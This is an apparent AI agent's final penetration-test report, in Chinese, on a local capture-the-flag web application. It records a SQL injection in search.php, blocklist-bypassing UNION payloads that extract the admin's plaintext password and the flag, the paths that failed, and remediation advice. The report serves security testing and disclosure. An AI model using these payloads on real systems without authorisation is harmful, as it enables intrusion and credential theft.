# Action Call Record

## Action

- Name: directly_answer
- Human Readable Thought: 

## Params

```json
{"@action":"directly_answer","answer_payload":"## 结论\n\n**Flag：`flag{787d5a7f-ec79-4620-99c5-17c50dced80a}`**\n\n获取路径：`search.php` 双引号 SQL 注入 → UNION 读出 `users` 表凭据 `admin:ThisIsBestPassword` → 用该明文口令登录 `/login.php`，服务端直接回显 flag。\n\n## 目标信息\n\n| 项 | 值 |\n|---|---|\n| 地址 | http://127.0.0.1:8080/ |\n| 应用 | PHPAbUsers（Apache 2.4.54 / PHP 7.4.33 / MySQL） |\n| 页面 | `/index.php`、`/search.php`、`/login.php` |\n\n## 漏洞与利用\n\n### 1. search.php SQL 注入（Critical）\n\n源码逻辑：\n```php\n$sql = \"SELECT * from users where username=\\\"\". filter_chars($_REQUEST[\"username\"]).\"\\\"\";\n```\n`filter_chars()` 只用 `preg_match` 拦截空白字符和 `and|null|where|limit|like|substring|substr`，**既未参数化也未转义**，且拼接使用双引号。\n\n逐步验证：\n\n| 步骤 | Payload | 观测 |\n|---|---|---|\n| 闭合确认 | `admin\"#` | 由 `No results` 变为 `User exists: admin` |\n| 列数判定 | `x\"union/**/select/**/1,2,3#` | `User exists: 2`（3 列，第 2 列回显在 username 位） |\n| 凭据提取 | `x\"union/**/select/**/1,concat(username,0x3a,password),3/**/from/**/users#` | `User exists: admin:ThisIsBestPassword` |\n| 库表枚举 | `x\"union/**/select/**/1,group_concat(table_name),3/**/from/**/information_schema.tables#` | 成功读 `information_schema` |\n\n过滤绕过要点：用 `/**/` 替代空格（`\\s` 被拦）、避开黑名单关键字，`union`/`select`/`from`/`concat` 均不在黑名单。\n\n前期多次单引号 payload 失败的原因被源码证实——拼接用的是双引号，与转义无关。\n\n### 2. 明文口令存储/比较（Medium）\n\n`login.php` 用预处理语句绑定 `username`/`password`，但密码在库中明文存储，且 `$password === $row[\"password\"]` 直接比较，未使用 `password_hash`/`password_verify`。数据库一经读取即可直接获得可用凭据（本次即通过注入取得）。\n\n## 已验证的无效路径\n\n- 单引号注入、`' OR '1'='1`、`admin'#`、`admin'--`、宽字节 `%bf%27`、password 字段注入、数组参数、超长密码：全部返回 `No results` / `Error!`，不成立。\n- 44 个常见弱口令（admin、123456、password、phpabusers 等）全部失败，登录非弱口令可破。\n- 62 条路径枚举（beta/forgot/flag.txt/dashboard/server-status/.git/备份/phps）除 `.htaccess`、`/server-status` 403 外全部 404；容器内 `/var/www/html` 仅 4 个文件，确认无其他入口。\n\n## 修复建议\n\n1. `search.php` 改预处理语句（`bind_param`），入参统一用 `$_POST`；黑名单过滤不能作为 SQL 注入防护。\n2. 密码用 `password_hash(PASSWORD_DEFAULT)` 存储，登录用 `password_verify` 校验；数据库中不放明文。\n3. 数据库账号最小权限，移除对 `information_schema` 与非必要库的访问。\n4. flag 不应与业务凭据处于同一可注入读取面。\n\n已通过 `cybersecurity-risk` 上报两条风险：`[CRITICAL] search.php SQL Injection`（risk_hash `8b102de866fed4f2d6c54003129caf37`）、`[WARNING] Plaintext password storage`（risk_hash `2bb401ddb11dee918b16f965ac6c7c85`）。","identifier":"final_pentest_report"}
```

